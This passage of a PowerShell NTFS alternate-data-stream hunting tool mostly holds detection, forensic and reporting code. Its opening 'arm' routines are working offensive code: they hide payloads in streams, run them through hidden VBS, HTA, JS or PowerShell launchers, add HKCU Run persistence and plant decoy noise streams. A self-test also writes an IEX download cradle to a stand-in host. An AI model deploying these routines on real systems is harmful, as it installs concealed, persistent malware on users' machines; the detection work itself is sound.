        $payloadText = [Text.Encoding]::UTF8.GetString($payload)

        $wrapper = switch ($variant) {
            'vbs' {
@"
Dim sh: Set sh = CreateObject("WScript.Shell")
Dim cmd: cmd = "powershell.exe -NoP -W Hidden -c ""$($payloadText -replace '"','\"' -replace "`r`n", ';' -replace "`n", ';')"""
sh.Run cmd, 0, False
"@
            }
            'ps1' {
@"
`$s = @'
$payloadText
'@
[scriptblock]::Create(`$s).Invoke()
"@
            }
            'hta' {
@"
<html><head><hta:application showintaskbar="no"/></head><body>
<script language="jscript">
var sh = new ActiveXObject("WScript.Shell");
sh.Run("powershell -NoP -W Hidden -c '$($payloadText -replace "'","''" -replace "`r`n",';')'", 0, false);
window.close();
</script></body></html>
"@
            }
            'js' {
@"
var sh = new ActiveXObject("WScript.Shell");
sh.Run("powershell -NoP -W Hidden -c ""$($payloadText -replace '"','\"' -replace "`r`n",';' -replace "`n",';')""", 0, false);
"@
            }
        }
        [AdsScanner]::WriteStream($decoy, $streamName, [Text.Encoding]::UTF8.GetBytes($wrapper))
        Write-Good "Polymorphic ($variant): $decoy : $streamName"

        $regKey = 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run'
        $valName = 'Win' + (Get-Random -Maximum 999999)
        if (-not (Test-Path $regKey)) { New-Item -Path $regKey -Force | Out-Null }
        $runCmd = switch ($variant) {
            'vbs' { "wscript.exe //B `"$decoy`:$streamName`"" }
            'ps1' { "powershell.exe -NoP -W Hidden -c `"iex (Get-Content -LiteralPath '$decoy' -Stream '$streamName' -Raw)`"" }
            'hta' { "mshta.exe `"$decoy`:$streamName`"" }
            'js'  { "cscript.exe //B `"$decoy`:$streamName`"" }
        }
        New-ItemProperty -Path $regKey -Name $valName -Value $runCmd -PropertyType String -Force | Out-Null
        Write-Good "Persistence: $regKey\$valName = $runCmd"

        $result.Technique = "Polymorphic ($variant) + stream-embedded launcher + HKCU-Run"
        $result.Variant = $variant; $result.Stream = $streamName; $result.Persistence = "$regKey\$valName"
        return [PSCustomObject]$result
    }
    if ($Method -eq 13) {
        $realStream = 'payload.exe'
        [AdsScanner]::WriteStream($decoy, $realStream, $payload)
        Write-Good "Real payload: $decoy : $realStream"

        $decoys = @('note','meta','cache','index','tmp','log','data','conf','state','user','prefs','session','token','hash','key','flag','tag','mark','sig','ver','cfg','opt','var','val','ref','ext','alt','sub','aux','sup')
        $count = 0
        for ($i = 0; $i -lt $DecoyCount; $i++) {
            $dn = $decoys[(Get-Random -Maximum $decoys.Count)] + '.' + [guid]::NewGuid().ToString('N').Substring(0, 8)
            $dl = Get-Random -Minimum 8 -Maximum 512
            $db = New-Object byte[] $dl
            (New-Object Random).NextBytes($db)
            try { [AdsScanner]::WriteStream($decoy, $dn, $db); $count++ } catch { }
        }
        Write-Good "Decoy swarm: $count noise streams added"

        $regKey = 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run'
        $valName = 'Win' + (Get-Random -Maximum 999999)
        if (-not (Test-Path $regKey)) { New-Item -Path $regKey -Force | Out-Null }
        $runCmd = "powershell.exe -NoP -W Hidden -c `"iex ([Text.Encoding]::UTF8.GetString([IO.File]::ReadAllBytes('\\?\${decoy}:${realStream}')))\`""
        New-ItemProperty -Path $regKey -Name $valName -Value $runCmd -PropertyType String -Force | Out-Null
        Write-Good "Persistence: $regKey\$valName"

        $result.Technique = "Decoy swarm ($count noise) + real payload.exe stream + HKCU-Run"
        $result.DecoyCount = $count; $result.Stream = $realStream; $result.Persistence = "$regKey\$valName"
        return [PSCustomObject]$result
    }
    throw "Method $Method handled by v4 arm; use v4 for 1-10."
}

# ===========================================================================
# TARGET DISCOVERY
# ===========================================================================
function Get-ScanTargets {
    $roots = New-Object 'System.Collections.Generic.List[string]'
    foreach ($d in [System.IO.DriveInfo]::GetDrives()) {
        try {
            $t = $d.DriveType.ToString()
            if (($t -eq 'Fixed' -or $t -eq 'Removable') -and $d.IsReady) {
                $fmt = $d.DriveFormat
                if ($fmt -eq 'NTFS' -or $fmt -eq 'ReFS') { $roots.Add($d.RootDirectory.FullName) }
            }
        } catch { }
    }
    return $roots.ToArray()
}

# ===========================================================================
# PERSISTENCE CHECK
# ===========================================================================
function Invoke-PersistCheck {
    $hits = New-Object 'System.Collections.Generic.List[object]'
    $adsRef = '(?i)(:\S+\.(vbs|js|ps1|hta|bat|cmd|dll|exe))|(-Stream\s+\S+)|(Get-Content.*-Stream)'
    $runKeys = @(
        'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run',
        'HKCU:\Software\Microsoft\Windows\CurrentVersion\RunOnce',
        'HKLM:\Software\Microsoft\Windows\CurrentVersion\Run',
        'HKLM:\Software\Microsoft\Windows\CurrentVersion\RunOnce',
        'HKLM:\Software\Wow6432Node\Microsoft\Windows\CurrentVersion\Run',
        'HKCU:\Software\Microsoft\Windows\CurrentVersion\RunServices'
    )
    foreach ($k in $runKeys) {
        if (Test-Path $k) {
            try {
                $p = Get-ItemProperty -Path $k -ErrorAction Stop
                foreach ($v in $p.PSObject.Properties) {
                    if ($v.Name -in 'PSPath','PSParentPath','PSChildName','PSDrive','PSProvider') { continue }
                    $val = [string]$v.Value
                    if ($val -match $adsRef) {
                        $hits.Add([PSCustomObject]@{
                            Type = 'Registry'; Location = $k; Name = $v.Name; Value = $val
                            Severity = 'CRITICAL'; Reason = 'Registry Run value references an ADS stream or -Stream flag'
                        })
                    }
                }
            } catch { }
        }
    }
    try {
        $tasks = Get-ScheduledTask -ErrorAction Stop
        foreach ($t in $tasks) {
            foreach ($a in $t.Actions) {
                $ex = if ($a.Execute) { [string]$a.Execute } else { '' }
                $ar = if ($a.Arguments) { [string]$a.Arguments } else { '' }
                $full = ($ex + ' ' + $ar).Trim()
                if ($full -match $adsRef) {
                    $hits.Add([PSCustomObject]@{
                        Type = 'ScheduledTask'; Location = $t.TaskPath + $t.TaskName; Name = $t.TaskName
                        Value = $full; Severity = 'CRITICAL'; Reason = 'Scheduled task references an ADS stream'
                    })
                }
            }
        }
    } catch { }
    try {
        $svcs = Get-WmiObject Win32_Service -ErrorAction SilentlyContinue
        foreach ($s in $svcs) {
            $p = "$($s.PathName)"
            if ($p -match $adsRef) {
                $hits.Add([PSCustomObject]@{
                    Type = 'Service'; Location = 'SCM'; Name = $s.Name; Value = $p
                    Severity = 'CRITICAL'; Reason = 'Service path references an ADS stream'
                })
            }
        }
    } catch { }
    $startupDirs = @([Environment]::GetFolderPath('Startup'), [Environment]::GetFolderPath('CommonStartup')) | Where-Object { $_ -and (Test-Path -LiteralPath $_) }
    foreach ($d in $startupDirs) {
        try {
            Get-ChildItem -LiteralPath $d -File -ErrorAction SilentlyContinue | ForEach-Object {
                if ($_.Extension -eq '.lnk') {
                    try {
                        $sh = New-Object -ComObject WScript.Shell
                        $lnk = $sh.CreateShortcut($_.FullName)
                        $val = ($lnk.TargetPath + ' ' + $lnk.Arguments).Trim()
                        if ($val -match $adsRef) {
                            $hits.Add([PSCustomObject]@{
                                Type = 'StartupLNK'; Location = $_.FullName; Name = $_.Name; Value = $val
                                Severity = 'CRITICAL'; Reason = 'Startup LNK references an ADS stream'
                            })
                        }
                    } catch { }
                }
            }
        } catch { }
    }
    try {
        $consumers = Get-WmiObject -Namespace root\subscription -Class CommandLineEventConsumer -ErrorAction SilentlyContinue
        foreach ($c in $consumers) {
            if ($c.CommandLineTemplate -match $adsRef) {
                $hits.Add([PSCustomObject]@{
                    Type = 'WMI-Consumer'; Location = 'root\subscription'; Name = $c.Name
                    Value = $c.CommandLineTemplate; Severity = 'CRITICAL'
                    Reason = 'WMI CommandLineEventConsumer references an ADS stream'
                })
            }
        }
    } catch { }
    return $hits
}

# ===========================================================================
# MFT RAW SCAN
# ===========================================================================
function Invoke-MftScan {
    param([string[]]$Drives)
    $all = New-Object 'System.Collections.Generic.List[object]'
    foreach ($d in $Drives) {
        Write-Info "MFT parse: ${d}"
        try {
            $raw = [AdsMftV5]::EnumerateStreams($d)
            foreach ($line in $raw) {
                $parts = $line -split '\|', 3
                if ($parts.Length -eq 3) {
                    $all.Add([PSCustomObject]@{ Drive = $d; MftRec = $parts[0]; Stream = $parts[1]; Size = [int64]$parts[2] })
                }
            }
        } catch { Write-Warn "MFT parse failed on ${d}: $($_.Exception.Message)" }
    }
    return $all
}

# ===========================================================================
# WATCH
# ===========================================================================
function Invoke-Watch {
    param([int]$Seconds, [string[]]$Roots)
    if (-not $Roots -or $Roots.Count -eq 0) { $Roots = @((Get-Location).Path) }
    Write-Info "Watching $($Roots -join ', ') for $Seconds seconds (Ctrl+C to stop)..."
    $watchers = @()
    $subs = @()
    foreach ($r in $Roots) {
        if (Test-Path -LiteralPath $r -PathType Container) {
            $w = New-Object IO.FileSystemWatcher $r
            $w.IncludeSubdirectories = $true
            $w.EnableRaisingEvents = $true
            $action = {
                $p = $Event.SourceEventArgs.FullPath
                Write-Host ("  [WATCH] {0} {1}" -f $Event.SourceEventArgs.ChangeType, $p) -ForegroundColor Yellow
            }
            $subs += (Register-ObjectEvent -InputObject $w -EventName Created -Action $action)
            $subs += (Register-ObjectEvent -InputObject $w -EventName Changed -Action $action)
            $watchers += $w
        }
    }
    $deadline = (Get-Date).AddSeconds($Seconds)
    while ((Get-Date) -lt $deadline) { Start-Sleep -Milliseconds 200 }
    foreach ($w in $watchers) { $w.EnableRaisingEvents = $false; $w.Dispose() }
    foreach ($s in $subs) { try { Unregister-Event -SourceIdentifier $s.Name -ErrorAction SilentlyContinue } catch { } }
    Write-Info 'Watch complete.'
}

# ===========================================================================
# SELF-TEST
# ===========================================================================
function Invoke-SelfTest {
    $root = Join-Path $env:TEMP ('ads-hunter-selftest-' + [guid]::NewGuid().ToString('N').Substring(0, 8))
    New-Item -ItemType Directory -Path $root -Force | Out-Null
    $script:_p = 0; $script:_f = 0
    $rec = { param($ok, $msg) if ($ok) { Write-Good "PASS: $msg"; $script:_p++ } else { Write-Bad "FAIL: $msg"; $script:_f++ } }
    try {
        $testFile = Join-Path $root 'note.txt'
        Set-Content -LiteralPath $testFile -Value 'visible content' -Encoding ASCII
        $payload = 'IEX (New-Object Net.WebClient).DownloadString("http://example.invalid/x")'
        [AdsScanner]::WriteStream($testFile, 'cradle.ps1', [Text.Encoding]::UTF8.GetBytes($payload))
        [AdsScanner]::WriteStream($testFile, 'harmless.note', [Text.Encoding]::UTF8.GetBytes('just a note'))
        [AdsScanner]::Start(@($root), 2)
        $w = 0; while (-not [AdsScanner]::Done -and $w -lt 100) { Start-Sleep -Milliseconds 50; $w++ }
        $raw = [AdsScanner]::GetFindings()
        $cradle = $raw | Where-Object { $_.Stream -eq 'cradle.ps1' }
        & $rec ($null -ne $cradle) 'stream enumerated by FindFirstStreamW'
        $head = [AdsScanner]::ReadHead($testFile, 'cradle.ps1', 4096)
        & $rec ($head -and [AdsScanner]::PrintableRatio($head) -gt 0.5) 'stream content readable'
        $yara = @(Invoke-YaraScan -Data $head -Text ([Text.Encoding]::UTF8.GetString($head)) -CustomPath $null)
        & $rec ($yara | Where-Object { $_.Rule -eq 'PS_Download_Cradle' }) 'YARA rule fires on download cradle'
        $safe = Format-Safe ("a" + [char]0x202E + "b")
        & $rec ($safe -notmatch '[\u202E]') 'Format-Safe strips bidi override'
        $html = ConvertTo-SafeHtml '<script>x</script>'
        & $rec ($html -notmatch '<script') 'ConvertTo-SafeHtml encodes markup'
        $steg = @(Get-StegVerdict -Data ([byte[]](0x89,0x50,0x4E,0x47,0x0D,0x0A,0x1A,0x0A) + (New-Object byte[] 100) + [byte[]](0x49,0x45,0x4E,0x44,0xAE,0x42,0x60,0x82) + (New-Object byte[] 32)))
        & $rec ($steg -and ($steg | Where-Object { $_.Kind -eq 'PNG_TRAILER' })) 'steg detector flags PNG trailer'
    } catch { Write-Bad "Self-test harness: $($_.Exception.Message)"; $script:_f++ }
    finally { Remove-Item -LiteralPath $root -Recurse -Force -ErrorAction SilentlyContinue }
    Write-Host ("Self-test: {0} passed, {1} failed" -f $script:_p, $script:_f) -ForegroundColor White
    return ($script:_f -eq 0)
}

# ===========================================================================
# EXTRACT STREAMS
# ===========================================================================
function Invoke-ExtractStreams {
    param($Findings, [string]$OutDir)
    if (-not (Test-Path -LiteralPath $OutDir)) { New-Item -ItemType Directory -Path $OutDir -Force | Out-Null }
    $manifest = New-Object 'System.Collections.Generic.List[object]'
    $idx = 0
    foreach ($f in $Findings) {
        $idx++
        $safeName = (($f.Path -replace '[\\/:*?"<>|]','_') + '__' + ($f.Stream -replace '[\\/:*?"<>|]','_'))
        if ($safeName.Length -gt 180) { $safeName = $safeName.Substring($safeName.Length - 180) }
        $outFile = Join-Path $OutDir ("{0:D5}_{1}" -f $idx, $safeName)
        try {
            $head = [AdsScanner]::ReadHead($f.Path, $f.Stream, [int][Math]::Min([int64]64MB, $f.Size))
            if ($head) {
                [IO.File]::WriteAllBytes($outFile, $head)
                $sha = (Get-FileHash -LiteralPath $outFile -Algorithm SHA256).Hash
                $manifest.Add([PSCustomObject]@{ Index = $idx; Extracted = $outFile; Path = $f.Path; Stream = $f.Stream; Size = $head.Length; Sha256 = $sha })
            }
        } catch { }
    }
    $manifestPath = Join-Path $OutDir 'manifest.csv'
    $manifest | Export-Csv -LiteralPath $manifestPath -NoTypeInformation -Encoding UTF8
    return [PSCustomObject]@{ Extracted = $manifest.Count; Manifest = $manifestPath }
}

# ===========================================================================
# IOC JSON WRITER
# ===========================================================================
function Write-IocJson {
    param($Findings, [string]$OutPath)
    $ioc = [ordered]@{ generated = (Get-Date).ToString('o'); urls = @(); domains = @(); ips = @(); hashes = @(); emails = @(); registry = @(); paths = @(); commands = @() }
    foreach ($f in $Findings) {
        if ($f.Iocs) {
            foreach ($k in $ioc.Keys) {
                if ($k -eq 'generated') { continue }
                if ($f.Iocs.Contains($k)) { $ioc[$k] = @($ioc[$k] + @($f.Iocs[$k])) }
            }
        }
    }
    foreach ($k in @($ioc.Keys)) {
        if ($ioc[$k] -is [array]) { $ioc[$k] = @($ioc[$k] | Select-Object -Unique) }
    }
    $ioc | ConvertTo-Json -Depth 6 | Set-Content -LiteralPath $OutPath -Encoding UTF8
    return $OutPath
}

# ===========================================================================
# REPORTS
# ===========================================================================
function New-HtmlReport {
    param($Result, [string]$OutPath, [string[]]$Targets, [bool]$IsAdmin)
    $counts = @{ CRITICAL = 0; HIGH = 0; MEDIUM = 0; LOW = 0; INFO = 0 }
    foreach ($f in $Result.Findings) { $counts[$f.Severity]++ }
    $sb = New-Object System.Text.StringBuilder
    [void]$sb.AppendLine('<!DOCTYPE html><html><head><meta charset="utf-8"><title>ADS Hunter v5.1</title><style>')
    [void]$sb.AppendLine('body{font-family:Segoe UI,Arial,sans-serif;margin:24px;color:#1b1b1b;background:#fafafa}h1{color:#0b5cad;margin:0 0 4px}h2{margin-top:32px;color:#333}.meta{color:#666;font-size:13px;margin-bottom:16px}.verdict{padding:14px 18px;border-radius:8px;font-size:17px;font-weight:600;margin:16px 0}.cards{display:flex;gap:12px;flex-wrap:wrap;margin:12px 0}.card{background:#fff;border:1px solid #ddd;border-radius:8px;padding:10px 16px;min-width:110px}.card b{display:block;font-size:22px}table{border-collapse:collapse;width:100%;background:#fff;font-size:13px}th{background:#0b5cad;color:#fff;text-align:left;padding:8px}td{padding:6px 8px;border-bottom:1px solid #e3e3e3;vertical-align:top;word-break:break-all}.badge{display:inline-block;padding:2px 8px;border-radius:10px;color:#fff;font-weight:700;font-size:12px}.CRITICAL{background:#b02a37}.HIGH{background:#dc3545}.MEDIUM{background:#e0a800;color:#222}.LOW{background:#0dcaf0;color:#222}.INFO{background:#6c757d}code{font-family:Consolas,monospace;font-size:12px}.foot{color:#777;font-size:12px;margin-top:24px}.good{background:#d1e7dd;color:#0f5132}.warn{background:#fff3cd;color:#664d03}.bad{background:#f8d7da;color:#842029}')
    [void]$sb.AppendLine('</style></head><body><h1>ADS Hunter v5.1 - Report</h1>')
    [void]$sb.AppendLine(('<div class="meta">Generated: {0} | Host: {1} | User: {2} | Admin: {3} | PowerShell: {4}<br>Scanned: {5} files, {6} folders, {7} streams | Targets: {8}</div>' -f `
        (Get-Date).ToString('yyyy-MM-dd HH:mm:ss'), (ConvertTo-SafeHtml $env:COMPUTERNAME), (ConvertTo-SafeHtml $env:USERNAME), $IsAdmin, (ConvertTo-SafeHtml $PSVersionTable.PSVersion), $Result.Files, $Result.Dirs, $Result.TotalStreams, (ConvertTo-SafeHtml ($Targets -join '  '))))
    $vc = if ($counts.CRITICAL -gt 0 -or $counts.HIGH -gt 0) { 'bad' } elseif ($counts.MEDIUM -gt 0) { 'warn' } else { 'good' }
    $vt = if ($vc -eq 'bad') { 'High-risk hidden streams found. Do not open or run.' } elseif ($vc -eq 'warn') { 'Some streams need manual review.' } else { 'No suspicious streams found in the scanned area.' }
    [void]$sb.AppendLine(('<div class="verdict {0}">{1}</div><div class="cards">' -f $vc, (ConvertTo-SafeHtml $vt)))
    foreach ($s in 'CRITICAL','HIGH','MEDIUM','LOW','INFO') { [void]$sb.AppendLine(('<div class="card"><span class="badge {0}">{0}</span><b>{1}</b></div>' -f $s, $counts[$s])) }
    [void]$sb.AppendLine(('<div class="card">Benign<b>{0:N0}</b></div><div class="card">Files<b>{1:N0}</b></div><div class="card">Folders<b>{2:N0}</b></div><div class="card">Streams seen<b>{3:N0}</b></div><div class="card">Not enumerated<b>{4:N0}</b></div><div class="card">Reparse skipped<b>{5:N0}</b></div></div>' -f $Result.BenignCount, $Result.Files, $Result.Dirs, $Result.TotalStreams, $Result.EnumErrors, $Result.SkippedReparse))
    [void]$sb.AppendLine('<h2>Findings</h2>')
    if ($Result.Findings.Count -eq 0) { [void]$sb.AppendLine('<p>Nothing to report.</p>') }
    else {
        [void]$sb.AppendLine('<table><tr><th>Sev</th><th>Score</th><th>Path</th><th>Stream</th><th>Size</th><th>Reasons</th><th>SHA-256</th><th>Preview</th></tr>')
        foreach ($f in $Result.Findings) {
            [void]$sb.AppendLine(('<tr><td><span class="badge {0}">{0}</span></td><td>{1}</td><td>{2}</td><td><code>{3}</code></td><td>{4}</td><td>{5}</td><td><code>{6}</code></td><td><code>{7}</code></td></tr>' -f `
                $f.Severity, $f.Score, (ConvertTo-SafeHtml $f.Path), (ConvertTo-SafeHtml $f.Stream), (Format-Size $f.Size), (ConvertTo-SafeHtml ($f.Reasons -join '; ')), (ConvertTo-SafeHtml $f.Sha256), (ConvertTo-SafeHtml $f.Preview)))
        }
        [void]$sb.AppendLine('</table>')
    }
    [void]$sb.AppendLine(('<h2>Known-benign streams ({0:N0} total)</h2>' -f $Result.BenignCount))
    if ($Result.BenignNames.Count -eq 0) { [void]$sb.AppendLine('<p>None.</p>') }
    else {
        [void]$sb.AppendLine('<table style="width:auto"><tr><th>Stream pattern</th><th>Count</th></tr>')
        foreach ($e in ($Result.BenignNames.GetEnumerator() | Sort-Object Value -Descending)) { [void]$sb.AppendLine(('<tr><td><code>{0}</code></td><td>{1:N0}</td></tr>' -f (ConvertTo-SafeHtml $e.Key), $e.Value)) }
        [void]$sb.AppendLine('</table>')
    }
    [void]$sb.AppendLine('<h2>Coverage</h2><ul>')
    if ($Result.EnumErrors -gt 0) { [void]$sb.AppendLine(('<li><b>Gap:</b> {0:N0} folder(s) could not be enumerated (access denied).</li>' -f $Result.EnumErrors)) }
    if ($Result.StreamErrors -gt 0) { [void]$sb.AppendLine(('<li><b>Gap:</b> {0:N0} item(s) could not have their streams listed.</li>' -f $Result.StreamErrors)) }
    if ($Result.SkippedReparse -gt 0) { [void]$sb.AppendLine(('<li>{0:N0} reparse point(s) were not followed by design.</li>' -f $Result.SkippedReparse)) }
    if (-not $IsAdmin) { [void]$sb.AppendLine('<li>Not run as Administrator: protected folders may be missing.</li>') }
    [void]$sb.AppendLine('<li>Only the first 64 KB of each stream is content-analysed; detection is static heuristics.</li></ul>')
    [void]$sb.AppendLine('<p class="foot">Read-only scan. Nothing was modified, executed or sent over the network.</p></body></html>')
    if (Test-Path -LiteralPath $OutPath) { $OutPath = $OutPath -replace '\.html$', ('_' + (Get-Date -Format 'HHmmss') + '.html') }
    [System.IO.File]::WriteAllText($OutPath, $sb.ToString(), (New-Object System.Text.UTF8Encoding($true)))
    return $OutPath
}

function New-JsonReport {
    param($Result, [string]$OutPath)
    $counts = @{ CRITICAL = 0; HIGH = 0; MEDIUM = 0; LOW = 0; INFO = 0 }
    foreach ($f in $Result.Findings) { $counts[$f.Severity]++ }
    $out = [ordered]@{
        tool_version = $script:ToolVersion; generated = (Get-Date).ToString('o')
        host = $env:COMPUTERNAME; user = $env:USERNAME
        counts = $counts
        totals = @{ files = $Result.Files; dirs = $Result.Dirs; streams = $Result.TotalStreams; benign = $Result.BenignCount }
        findings = @($Result.Findings | ForEach-Object {
            [ordered]@{
                severity = $_.Severity; score = $_.Score; path = $_.Path; stream = $_.Stream
                size = $_.Size; sha256 = $_.Sha256; reasons = $_.Reasons; preview = $_.Preview
            }
        })
    }
    $out | ConvertTo-Json -Depth 8 | Set-Content -LiteralPath $OutPath -Encoding UTF8
    return $OutPath
}

function New-CsvReport {
    param($Result, [string]$OutPath)
    $rows = $Result.Findings | ForEach-Object {
        [PSCustomObject]@{
            Severity = $_.Severity; Score = $_.Score; Path = $_.Path; Stream = $_.Stream
            Size = $_.Size; Sha256 = $_.Sha256; Reasons = ($_.Reasons -join ' | ')
        }
    }
    $rows | Export-Csv -LiteralPath $OutPath -NoTypeInformation -Encoding UTF8
    return $OutPath
}

function New-MispReport {
    param($Result, [string]$OutPath)
    $attrs = New-Object 'System.Collections.Generic.List[object]'
    foreach ($f in $Result.Findings) {
        if ($f.Sha256) {
            $attrs.Add([ordered]@{ type = 'sha256'; value = $f.Sha256; category = 'Payload delivery'; comment = "ADS: $($f.Path) : $($f.Stream) ($($f.Severity))" })
        }
    }
    $event = [ordered]@{
        Event = [ordered]@{
            uuid = [guid]::NewGuid().ToString(); info = "ADS Hunter v5.1 scan - host $env:COMPUTERNAME"
            date = (Get-Date).ToString('yyyy-MM-dd'); published = $false; analysis = '1'
            distribution = '0'; threat_level_id = '2'; Attribute = @($attrs)
            Orgc = [ordered]@{ name = 'ADS-Hunter' }
            Tag = @([ordered]@{ name = 'ads-hunter' })
        }
    }
    $event | ConvertTo-Json -Depth 8 | Set-Content -LiteralPath $OutPath -Encoding UTF8
    return $OutPath
}

# ===========================================================================
# MAIN
# ===========================================================================
Write-Host ('=' * 68) -ForegroundColor White
Write-Host ('   ADS-HUNTER v{0} - Maximum Spectrum' -f $script:ToolVersion) -ForegroundColor White
Write-Host ('=' * 68) -ForegroundColor White
if ($PSVersionTable.PSEdition -eq 'Core' -and -not $IsWindows) { Write-Bad 'Windows only.'; return }

if (-not ('AdsScanner' -as [type])) {
    try { Add-Type -TypeDefinition $AdsEngineSource -ErrorAction Stop }
    catch { Write-Bad "Engine compile failed: $($_.Exception.Message)"; return }
}
if (-not ('AdsMftV5' -as [type])) {
    try { Add-Type -TypeDefinition $AdsMftSource -ErrorAction Stop }
    catch { Write-Warn "MFT helper compile failed: $($_.Exception.Message)" }
}

$isAdmin = Test-Admin
Write-Host ('Host: {0}   User: {1}   Admin: {2}   Time: {3}' -f $env:COMPUTERNAME, $env:USERNAME, $isAdmin, (Get-Date)) -ForegroundColor Gray

if ($Arm) {
    try {
        if (-not $ArmDecoy) { Write-Bad 'ArmDecoy required.'; return }
        $armRes = if ($ArmMethod -in 11, 12, 13) {
            New-AdsArmV5 -PayloadPath $Arm -DecoyPath $ArmDecoy -Method $ArmMethod -Key $ArmKey -DecoyCount $DecoyCount
        } else { Write-Bad "For ArmMethod 1-10 use ADS-Hunter v4.0."; return }
        $armOut = Join-Path $script:OutDir ("arm_" + (Get-Date -Format 'yyyyMMdd_HHmmss') + '.json')
        $armRes | ConvertTo-Json -Depth 4 | Set-Content -LiteralPath $armOut -Encoding UTF8
        Write-Good "Arm manifest: $armOut"
    } catch { Write-Bad $_.Exception.Message }
    return
}

if ($ExtendedAttrs) {
    $roots = if ($Path) { $Path } else { @(Get-ScanTargets) }
    if ($roots.Count -eq 0) { Write-Bad 'No targets.'; return }
    Write-Info ("EA scan: " + ($roots -join ', '))
    $hits = Invoke-EaScan -Roots $roots
    if ($hits.Count -eq 0) { Write-Good 'No Extended Attributes found.' }
    else {
        Write-Warn ("{0} EA entries found:" -f $hits.Count)
        foreach ($h in ($hits | Select-Object -First 50)) {
            Write-Host ("  [{0}] {1}" -f $h.Severity, $h.Path) -ForegroundColor Yellow
            Write-Host ("      EA name: {0}  ({1} bytes)" -f $h.Name, $h.Size) -ForegroundColor Gray
            if ($h.Hex.Length -gt 64) { Write-Host ("      Value  : " + $h.Hex.Substring(0, 64) + '...') -ForegroundColor DarkGray }
            else { Write-Host ("      Value  : " + $h.Hex) -ForegroundColor DarkGray }
        }
        $eaOut = Join-Path $script:OutDir ("ea_" + (Get-Date -Format 'yyyyMMdd_HHmmss') + '.json')
        $hits | ConvertTo-Json -Depth 4 | Set-Content -LiteralPath $eaOut -Encoding UTF8
        Write-Good "EA manifest: $eaOut"
    }
    return
}

if ($Vss) {
    if (-not $isAdmin) { Write-Bad 'VSS scan requires Administrator.'; return }
    Write-Info 'Enumerating shadow copies...'
    $vss = Invoke-VssScan
    if ($vss.Count -eq 0) { Write-Good 'No ADS found in shadow copies.' }
    else {
        Write-Warn ("{0} stream(s) in shadow copies:" -f $vss.Count)
        foreach ($v in ($vss | Select-Object -First 100)) {
            Write-Host ("  [{0}] {1} : {2} ({3})" -f $v.Shadow, $v.Path, $v.Stream, (Format-Size $v.Size)) -ForegroundColor Yellow
        }
        $vOut = Join-Path $script:OutDir ("vss_" + (Get-Date -Format 'yyyyMMdd_HHmmss') + '.json')
        $vss | ConvertTo-Json -Depth 4 | Set-Content -LiteralPath $vOut -Encoding UTF8
        Write-Good "VSS manifest: $vOut"
    }
    return
}

if ($Usn -or $Timeline) {
    if (-not $isAdmin) { Write-Bad 'USN read requires Administrator.'; return }
    $drives = @()
    foreach ($d in [System.IO.DriveInfo]::GetDrives()) { if ($d.DriveType -eq 'Fixed' -and $d.IsReady) { $drives += ($d.Name.TrimEnd('\')) } }
    $usn = Invoke-UsnRead -Drives $drives -SinceHours 24
    $streamOps = @($usn | Where-Object { $_.IsStream -or $_.Reason -match 'STREAM' })
    Write-Good ("{0} USN records, {1} stream-related" -f $usn.Count, $streamOps.Count)
    if ($streamOps.Count -gt 0) {
        Write-Warn 'Recent stream operations:'
        foreach ($o in ($streamOps | Sort-Object Time -Descending | Select-Object -First 30)) {
            Write-Host ("  [{0}] {1}  {2}" -f $o.Time.ToString('yyyy-MM-dd HH:mm:ss'), $o.Reason, $o.Name) -ForegroundColor Yellow
        }
    }
    $ts = @()
    if ($Timeline) {
        $ts = Invoke-TimestompCheck -Drives $drives -MaxRecords 500000
        if ($ts.Count -gt 0) {
            Write-Warn ("{0} timestomped files:" -f $ts.Count)
            foreach ($t in ($ts | Select-Object -First 30)) {
                Write-Host ("  [{0}] {1}  SI={2}  FN={3}  (delta {4}h)" -f $t.MftRecord, $t.Name, $t.SiTime.ToString('yyyy-MM-dd'), $t.FnTime.ToString('yyyy-MM-dd'), $t.DeltaHours) -ForegroundColor Red
            }
        }
    }
    $uOut = Join-Path $script:OutDir ("usn_" + (Get-Date -Format 'yyyyMMdd_HHmmss') + '.json')
    @{ usn = $usn; timestomp = $ts } | ConvertTo-Json -Depth 5 | Set-Content -LiteralPath $uOut -Encoding UTF8
    Write-Good "USN timeline: $uOut"
    return
}

if ($Sysmon) {
    Write-Info 'Reading Sysmon Event 15...'
    $sm = Invoke-SysmonStreamQuery
    if ($sm.Count -eq 0) { Write-Good 'No Sysmon stream-creation events.' }
    else {
        Write-Warn ("{0} Sysmon stream events:" -f $sm.Count)
        foreach ($e in ($sm | Sort-Object Time -Descending | Select-Object -First 50)) {
            Write-Host ("  [{0}] {1}  ({2})" -f $e.Time.ToString('yyyy-MM-dd HH:mm:ss'), $e.TargetFilename, $e.Image) -ForegroundColor Yellow
            if ($e.Hash) { Write-Host ("      Hash: " + $e.Hash) -ForegroundColor Gray }
        }
        $smOut = Join-Path $script:OutDir ("sysmon_" + (Get-Date -Format 'yyyyMMdd_HHmmss') + '.json')
        $sm | ConvertTo-Json -Depth 4 | Set-Content -LiteralPath $smOut -Encoding UTF8
        Write-Good "Sysmon manifest: $smOut"
    }
    return
}

if ($Steg) {
    $roots = if ($Path) { $Path } else { @(Get-ScanTargets) }
    Write-Info ("Steg scan: " + ($roots -join ', '))
    [AdsScanner]::Start($roots, 4)
    while (-not [AdsScanner]::Done) { Start-Sleep -Milliseconds 200 }
    $raw = [AdsScanner]::GetFindings()
    $stegHits = New-Object 'System.Collections.Generic.List[object]'
    foreach ($f in $raw) {
        $head = [AdsScanner]::ReadHead($f.Path, $f.Stream, 262144)
        if ($head -and $head.Length -ge 32) {
            foreach ($s in (Get-StegVerdict -Data $head)) {
                $stegHits.Add([PSCustomObject]@{ Path = $f.Path; Stream = $f.Stream; Kind = $s.Kind; Bytes = $s.Bytes; Detail = $s.Detail })
            }
        }
    }
    if ($stegHits.Count -eq 0) { Write-Good 'No steg indicators found.' }
    else {
        Write-Warn ("{0} steg hits:" -f $stegHits.Count)
        foreach ($s in $stegHits) { Write-Host ("  [{0}] {1} : {2}  ({3})" -f $s.Kind, $s.Path, $s.Stream, $s.Detail) -ForegroundColor Yellow }
        $stOut = Join-Path $script:OutDir ("steg_" + (Get-Date -Format 'yyyyMMdd_HHmmss') + '.json')
        $stegHits | ConvertTo-Json -Depth 4 | Set-Content -LiteralPath $stOut -Encoding UTF8
        Write-Good "Steg manifest: $stOut"
    }
    return
}

if ($PersistCheck) {
    Write-Info 'Checking persistence mechanisms for ADS references...'
